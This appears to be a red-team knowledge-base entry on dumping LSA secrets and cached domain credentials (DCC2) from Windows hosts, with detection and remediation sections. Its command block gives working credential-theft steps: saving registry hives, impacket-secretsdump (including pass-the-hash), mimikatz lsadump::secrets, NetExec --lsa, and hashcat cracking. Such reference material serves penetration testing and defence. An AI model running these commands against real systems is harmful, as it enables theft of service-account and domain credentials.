---
id: CA-LSA-SECRETS
title: "LSA Secrets & Cached Domain Credential (DCC2) Extraction"
category: credential-access
attack: ["T1003.004", "T1003.005"]
platforms: ["windows", "ad"]
tags: ["lsa-secrets", "mscache", "dcc2", "secretsdump", "netexec"]
tools: ["impacket", "mimikatz", "netexec", "reg.exe"]
risk: high
---
# LSA Secrets & Cached Domain Credential (DCC2) Extraction

> **ATT&CK:** T1003.004, T1003.005 · **Category:** Credential Access · **Platforms:** windows, ad · **OPSEC risk:** high

## Overview

The SECURITY registry hive stores LSA secrets (service-account cleartext passwords, scheduled-task creds, DPAPI keys, AutoAdminLogon passwords) and cached domain logons (MSCacheV2 / DCC2 hashes) that let users log in while offline. With local admin/SYSTEM you decrypt these using the SYSTEM boot key. LSA secrets frequently yield plaintext service-account passwords that are directly reusable, while DCC2 hashes can be cracked offline to recover domain passwords.

## Commands

```bash
# Save the SECURITY hive (LSA secrets + DCC2) and SYSTEM hive (boot key) for offline decryption.
reg save HKLM\SECURITY security.save & reg save HKLM\SYSTEM system.save
# Offline decrypt LSA secrets and cached domain credentials from the saved hives.
impacket-secretsdump -security security.save -system system.save LOCAL
# Live reveal of LSA secrets, exposing service-account cleartext passwords and auto-logon creds.
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" exit
# NetExec pulls LSA secrets and cached creds remotely over SMB.
nxc smb <TARGET> -u <USER> -p <PASSWORD> --lsa
# Remote dump authenticating with pass-the-hash instead of a password.
impacket-secretsdump -hashes :<NTHASH> <DOMAIN>/<USER>@<TARGET>
# Crack recovered DCC2/MSCacheV2 cached credentials offline (slow, salted by username).
hashcat -m 2100 '<DCC2_HASH>' <WORDLIST>
```

## Detection & OPSEC

Requires local admin/SYSTEM. reg save spawns reg.exe with a revealing command line (Security 4688 / Sysmon EID 1) and drops hive files to disk (Sysmon EID 11 / FIM). Remote secretsdump and NetExec --lsa authenticate (4624 type 3, 4672), touch ADMIN$/C$ (5140/5145), drive the winreg/svcctl named pipes and often install a transient service (7045 / Sysmon EID 13). mimikatz lsadump::secrets opens LSASS/registry and is AV/EDR-signatured. DCC2 is PBKDF2-iterated and salted with the username, so cracking is very slow and strong passwords are effectively uncrackable; LSA cleartext secrets, by contrast, are immediately usable.

## Remediation

Reduce cached logons via GPO (CachedLogonsCount to 0-1 where connectivity allows). Eliminate cleartext LSA secrets: migrate services to gMSA/managed accounts and remove AutoAdminLogon DefaultPassword. Deploy LAPS, enable Credential Guard, disable or restrict RemoteRegistry, and apply SACLs to the SECURITY/SYSTEM keys. Monitor for 4688 reg.exe saving sensitive hives, 7045 service installs, type-3 admin logons from unusual sources, and remote-registry access patterns.

## References

- https://attack.mitre.org/techniques/T1003/004/
- https://attack.mitre.org/techniques/T1003/005/
- https://github.com/fortra/impacket

